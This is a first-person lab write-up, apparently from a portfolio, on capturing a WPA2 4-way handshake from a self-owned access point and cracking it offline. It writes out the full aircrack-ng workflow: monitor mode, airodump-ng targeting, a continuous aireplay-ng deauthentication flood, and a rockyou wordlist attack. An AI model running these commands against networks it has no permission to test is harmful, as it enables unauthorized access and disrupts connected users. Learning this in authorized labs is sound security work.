Title:

WPA2 handshake capture & offline password recovery — lab exercise

Disclaimer / Legal & ethical statement:

This work was performed only on equipment and networks I own or where I had explicit written permission to perform testing. It was conducted in an isolated lab environment with no production or third-party devices impacted. This repository documents the methodology and results for educational and portfolio purposes only.

Objective:

Demonstrate an end-to-end lab workflow for capturing a WPA2 4-way handshake from a controlled access point and performing offline password verification against that capture. The goal is to understand the wireless authentication process, learn how handshakes appear in packet captures, and test password-strength assumptions in a safe environment.

Hardware & software:

Wireless adapter: Qualcomm Atheros AR9271.
OS version: Kali GNU/Linux 2025.3.
Aircrack-ng suite 1.7.

Test network setup:

The target SSID and its credentials were configured on a local test device acting as an access point with no Internet uplink:

SSID: Lab1
Password: 123456780

All devices in the test were dedicated to the lab and contained no personal or third-party data. The AP and client devices were under my control.

Methodology:

1. Enabled the wireless adapter in a capture/inspection mode appropriate for passive traffic collection:

> sudo ip link set wlan1 down
> sudo airmon-ng start wlan1
> sudo ip link set wlan1 up

2. Identified the target test AP (ESSID/BSSID) and its operating channel:

> sudo airodump-ng wlan1

ESSID: Lab1
BSSID: 90:17:C8:XX:XX:XX
Channel: 11

3. Performed passive capture of wireless traffic on the AP channel until a WPA2 4-way handshake was observed in the capture file:

> sudo airodump-ng --bssid 90:17:C8:XX:XX:XX -c 11 -w captures wlan1

4. Deauthenticate connected devices to the target network:

> sudo aireplay-ng -0 0 -a 90:17:C8:XX:XX:XX wlan1

5. Performed offline verification of a guessed word/password list against the captured handshake to validate whether a provided password would succeed:

> sudo aircrack-ng captures-01.cap -w /usr/share/wordlists/rockyou.txt

6. Returned all test hardware and system network interfaces to normal managed/production modes after testing.

Results:

A valid WPA2 4-way handshake was captured for the lab AP.

The controlled lab password used in the test was validated against the capture using an offline wordlist.

After testing, the wireless environment and devices were restored to their normal state.

Responsible disclosure and ethics:

This exercise followed a strict “lab only” policy. If you ever discover vulnerabilities on third-party networks, follow a responsible disclosure process and obtain explicit permission before testing.
